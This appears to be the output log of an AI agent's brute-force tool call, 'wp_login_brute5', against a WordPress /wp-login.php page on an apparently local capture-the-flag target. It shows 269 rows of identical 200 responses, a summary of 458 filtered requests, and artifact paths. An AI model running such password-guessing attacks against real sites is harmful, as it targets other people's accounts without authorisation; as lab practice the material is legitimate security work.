190 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
191 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
192 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
193 | /wp-login.php | 200 | 9488 | 54ms | excluded-code
194 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
195 | /wp-login.php | 200 | 9488 | 52ms | excluded-code
196 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
197 | /wp-login.php | 200 | 9488 | 31ms | excluded-code
198 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
199 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
200 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
201 | /wp-login.php | 200 | 9488 | 38ms | excluded-code
202 | /wp-login.php | 200 | 9488 | 38ms | excluded-code
203 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
204 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
205 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
206 | /wp-login.php | 200 | 9488 | 47ms | excluded-code
207 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
208 | /wp-login.php | 200 | 9488 | 79ms | excluded-code
209 | /wp-login.php | 200 | 9488 | 58ms | excluded-code
210 | /wp-login.php | 200 | 9488 | 64ms | excluded-code
211 | /wp-login.php | 200 | 9488 | 66ms | excluded-code
212 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
213 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
214 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
215 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
216 | /wp-login.php | 200 | 9488 | 66ms | excluded-code
217 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
218 | /wp-login.php | 200 | 9488 | 52ms | excluded-code
219 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
220 | /wp-login.php | 200 | 9488 | 47ms | excluded-code
221 | /wp-login.php | 200 | 9488 | 52ms | excluded-code
222 | /wp-login.php | 200 | 9488 | 44ms | excluded-code
223 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
224 | /wp-login.php | 200 | 9488 | 67ms | excluded-code
225 | /wp-login.php | 200 | 9488 | 65ms | excluded-code
226 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
227 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
228 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
229 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
230 | /wp-login.php | 200 | 9488 | 64ms | excluded-code
231 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
232 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
233 | /wp-login.php | 200 | 9488 | 74ms | excluded-code
234 | /wp-login.php | 200 | 9488 | 64ms | excluded-code
235 | /wp-login.php | 200 | 9488 | 55ms | excluded-code
236 | /wp-login.php | 200 | 9488 | 63ms | excluded-code
237 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
238 | /wp-login.php | 200 | 9488 | 41ms | excluded-code
239 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
240 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
241 | /wp-login.php | 200 | 9488 | 64ms | excluded-code
242 | /wp-login.php | 200 | 9488 | 58ms | excluded-code
243 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
244 | /wp-login.php | 200 | 9488 | 95ms | excluded-code
245 | /wp-login.php | 200 | 9488 | 52ms | excluded-code
246 | /wp-login.php | 200 | 9488 | 44ms | excluded-code
247 | /wp-login.php | 200 | 9488 | 54ms | excluded-code
248 | /wp-login.php | 200 | 9488 | 76ms | excluded-code
249 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
250 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
251 | /wp-login.php | 200 | 9488 | 68ms | excluded-code
252 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
253 | /wp-login.php | 200 | 9488 | 38ms | excluded-code
254 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
255 | /wp-login.php | 200 | 9488 | 58ms | excluded-code
256 | /wp-login.php | 200 | 9488 | 47ms | excluded-code
257 | /wp-login.php | 200 | 9488 | 41ms | excluded-code
258 | /wp-login.php | 200 | 9488 | 44ms | excluded-code
259 | /wp-login.php | 200 | 9488 | 66ms | excluded-code
260 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
261 | /wp-login.php | 200 | 9488 | 52ms | excluded-code
262 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
263 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
264 | /wp-login.php | 200 | 9488 | 55ms | excluded-code
265 | /wp-login.php | 200 | 9488 | 43ms | excluded-code
266 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
267 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
268 | /wp-login.php | 200 | 9488 | 55ms | excluded-code
269 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
270 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
271 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
272 | /wp-login.php | 200 | 9488 | 42ms | excluded-code
273 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
274 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
275 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
276 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
277 | /wp-login.php | 200 | 9488 | 33ms | excluded-code
278 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
279 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
280 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
281 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
282 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
283 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
284 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
285 | /wp-login.php | 200 | 9488 | 66ms | excluded-code
286 | /wp-login.php | 200 | 9488 | 44ms | excluded-code
287 | /wp-login.php | 200 | 9488 | 44ms | excluded-code
288 | /wp-login.php | 200 | 9488 | 52ms | excluded-code
289 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
290 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
291 | /wp-login.php | 200 | 9488 | 64ms | excluded-code
292 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
293 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
294 | /wp-login.php | 200 | 9488 | 52ms | excluded-code
295 | /wp-login.php | 200 | 9488 | 54ms | excluded-code
296 | /wp-login.php | 200 | 9488 | 58ms | excluded-code
297 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
298 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
299 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
300 | /wp-login.php | 200 | 9488 | 55ms | excluded-code
301 | /wp-login.php | 200 | 9488 | 31ms | excluded-code
302 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
303 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
304 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
305 | /wp-login.php | 200 | 9488 | 44ms | excluded-code
306 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
307 | /wp-login.php | 200 | 9488 | 36ms | excluded-code
308 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
309 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
310 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
311 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
312 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
313 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
314 | /wp-login.php | 200 | 9488 | 38ms | excluded-code
315 | /wp-login.php | 200 | 9488 | 39ms | excluded-code
316 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
317 | /wp-login.php | 200 | 9488 | 38ms | excluded-code
318 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
319 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
320 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
321 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
322 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
323 | /wp-login.php | 200 | 9488 | 63ms | excluded-code
324 | /wp-login.php | 200 | 9488 | 63ms | excluded-code
325 | /wp-login.php | 200 | 9488 | 66ms | excluded-code
326 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
327 | /wp-login.php | 200 | 9488 | 54ms | excluded-code
328 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
329 | /wp-login.php | 200 | 9488 | 32ms | excluded-code
330 | /wp-login.php | 200 | 9488 | 67ms | excluded-code
331 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
332 | /wp-login.php | 200 | 9488 | 44ms | excluded-code
333 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
334 | /wp-login.php | 200 | 9488 | 47ms | excluded-code
335 | /wp-login.php | 200 | 9488 | 41ms | excluded-code
336 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
337 | /wp-login.php | 200 | 9488 | 41ms | excluded-code
338 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
339 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
340 | /wp-login.php | 200 | 9488 | 63ms | excluded-code
341 | /wp-login.php | 200 | 9488 | 37ms | excluded-code
342 | /wp-login.php | 200 | 9488 | 41ms | excluded-code
343 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
344 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
345 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
346 | /wp-login.php | 200 | 9488 | 39ms | excluded-code
347 | /wp-login.php | 200 | 9488 | 41ms | excluded-code
348 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
349 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
350 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
351 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
352 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
353 | /wp-login.php | 200 | 9488 | 43ms | excluded-code
354 | /wp-login.php | 200 | 9488 | 52ms | excluded-code
355 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
356 | /wp-login.php | 200 | 9488 | 43ms | excluded-code
357 | /wp-login.php | 200 | 9488 | 66ms | excluded-code
358 | /wp-login.php | 200 | 9488 | 54ms | excluded-code
359 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
360 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
361 | /wp-login.php | 200 | 9488 | 54ms | excluded-code
362 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
363 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
364 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
365 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
366 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
367 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
368 | /wp-login.php | 200 | 9488 | 72ms | excluded-code
369 | /wp-login.php | 200 | 9488 | 47ms | excluded-code
370 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
371 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
372 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
373 | /wp-login.php | 200 | 9488 | 44ms | excluded-code
374 | /wp-login.php | 200 | 9488 | 44ms | excluded-code
375 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
376 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
377 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
378 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
379 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
380 | /wp-login.php | 200 | 9488 | 47ms | excluded-code
381 | /wp-login.php | 200 | 9488 | 70ms | excluded-code
382 | /wp-login.php | 200 | 9488 | 59ms | excluded-code
383 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
384 | /wp-login.php | 200 | 9488 | 47ms | excluded-code
385 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
386 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
387 | /wp-login.php | 200 | 9488 | 38ms | excluded-code
388 | /wp-login.php | 200 | 9488 | 43ms | excluded-code
389 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
390 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
391 | /wp-login.php | 200 | 9488 | 73ms | excluded-code
392 | /wp-login.php | 200 | 9488 | 58ms | excluded-code
393 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
394 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
395 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
396 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
397 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
398 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
399 | /wp-login.php | 200 | 9488 | 63ms | excluded-code
400 | /wp-login.php | 200 | 9488 | 47ms | excluded-code
401 | /wp-login.php | 200 | 9488 | 63ms | excluded-code
402 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
403 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
404 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
405 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
406 | /wp-login.php | 200 | 9488 | 77ms | excluded-code
407 | /wp-login.php | 200 | 9488 | 71ms | excluded-code
408 | /wp-login.php | 200 | 9488 | 89ms | excluded-code
409 | /wp-login.php | 200 | 9488 | 65ms | excluded-code
410 | /wp-login.php | 200 | 9488 | 72ms | excluded-code
411 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
412 | /wp-login.php | 200 | 9488 | 40ms | excluded-code
413 | /wp-login.php | 200 | 9488 | 64ms | excluded-code
414 | /wp-login.php | 200 | 9488 | 65ms | excluded-code
415 | /wp-login.php | 200 | 9488 | 54ms | excluded-code
416 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
417 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
418 | /wp-login.php | 200 | 9488 | 41ms | excluded-code
419 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
420 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
421 | /wp-login.php | 200 | 9488 | 40ms | excluded-code
422 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
423 | /wp-login.php | 200 | 9488 | 39ms | excluded-code
424 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
425 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
426 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
427 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
428 | /wp-login.php | 200 | 9488 | 75ms | excluded-code
429 | /wp-login.php | 200 | 9488 | 40ms | excluded-code
430 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
431 | /wp-login.php | 200 | 9488 | 61ms | excluded-code
432 | /wp-login.php | 200 | 9488 | 54ms | excluded-code
433 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
434 | /wp-login.php | 200 | 9488 | 57ms | excluded-code
435 | /wp-login.php | 200 | 9488 | 35ms | excluded-code
436 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
437 | /wp-login.php | 200 | 9488 | 53ms | excluded-code
438 | /wp-login.php | 200 | 9488 | 62ms | excluded-code
439 | /wp-login.php | 200 | 9488 | 50ms | excluded-code
440 | /wp-login.php | 200 | 9488 | 55ms | excluded-code
441 | /wp-login.php | 200 | 9488 | 52ms | excluded-code
442 | /wp-login.php | 200 | 9488 | 46ms | excluded-code
443 | /wp-login.php | 200 | 9488 | 44ms | excluded-code
444 | /wp-login.php | 200 | 9488 | 60ms | excluded-code
445 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
446 | /wp-login.php | 200 | 9488 | 56ms | excluded-code
447 | /wp-login.php | 200 | 9488 | 48ms | excluded-code
448 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
449 | /wp-login.php | 200 | 9488 | 45ms | excluded-code
450 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
451 | /wp-login.php | 200 | 9488 | 51ms | excluded-code
452 | /wp-login.php | 200 | 9488 | 47ms | excluded-code
453 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
454 | /wp-login.php | 200 | 9488 | 38ms | excluded-code
455 | /wp-login.php | 200 | 9488 | 44ms | excluded-code
456 | /wp-login.php | 200 | 9488 | 49ms | excluded-code
457 | /wp-login.php | 200 | 9488 | 44ms | excluded-code
458 | /wp-login.php | 200 | 9488 | 48ms | excluded-code

[info] multi-packet summary: requests=458, sent=458, responses=458, filtered=458, errors=0, status=map[200:458]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/42_do_http_request_wp_login_brute5/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/42_do_http_request_wp_login_brute5/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/42_do_http_request_wp_login_brute5/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/42_do_http_request_wp_login_brute5/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/42_do_http_request_wp_login_brute5/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/42_do_http_request_wp_login_brute5/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/31_session_20261201_d3b52/task_react-http12700132828get_flag_from_r-3Mq5EHp1/tool_calls/42_do_http_request_wp_login_brute5/manifest.json)
